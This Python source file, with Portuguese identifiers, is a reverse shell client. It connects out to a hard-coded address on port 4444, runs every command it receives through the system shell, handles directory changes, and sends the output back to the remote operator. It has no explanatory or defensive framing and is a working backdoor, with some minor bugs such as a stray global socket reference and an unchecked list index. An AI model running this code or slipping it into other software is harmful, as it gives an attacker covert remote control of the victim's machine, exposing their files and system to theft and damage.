import socket
import subprocess
import os

def receber_lista(conexao):
    buffer = bytearray()
    resultado = []
    while True:
        dados = conexao.recv(1024)
        if not dados:
            break
        buffer.extend(dados)
        palavras = buffer.split()
        if buffer and not buffer[-1:].isspace():
            buffer = bytearray(palavras[-1]) if palavras else buffer
            completas = palavras[:-1]
        else:
            buffer.clear()
            completas = palavras
        if completas:
            resultado.extend(palavra.decode("utf-8") for palavra in completas)
    
        if resultado[0] == "cd" and len(resultado) > 1:
            os.chdir(" ".join(resultado[1:]))
            local = subprocess.run("cd", shell=True, capture_output=True, text=True)
            client.sendall(f"{local.stdout}>".encode("utf-8"))
        else:
            comando = subprocess.run(" ".join(resultado), shell=True, capture_output=True, text=True)
            if comando.stderr:
                client.sendall(f"{comando.stderr}>".encode("utf-8"))
            print(comando.stdout)
            local = subprocess.run("cd", shell=True, capture_output=True, text=True)
            client.sendall(f"{comando.stdout}".encode("utf-8"))
            client.sendall(f"{local.stdout}>".encode("utf-8"))

        resultado.clear()

    if buffer:
        resultado.extend(palavra.decode("utf-8") for palavra in buffer.split())
    return resultado


with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
    client.connect(("192.168.15.12", 4444))
    resultado = subprocess.run("cd", shell=True, capture_output=True, text=True)
    client.sendall(f"{resultado.stdout}>".encode("utf-8"))
    dados_recebidos = receber_lista(client)


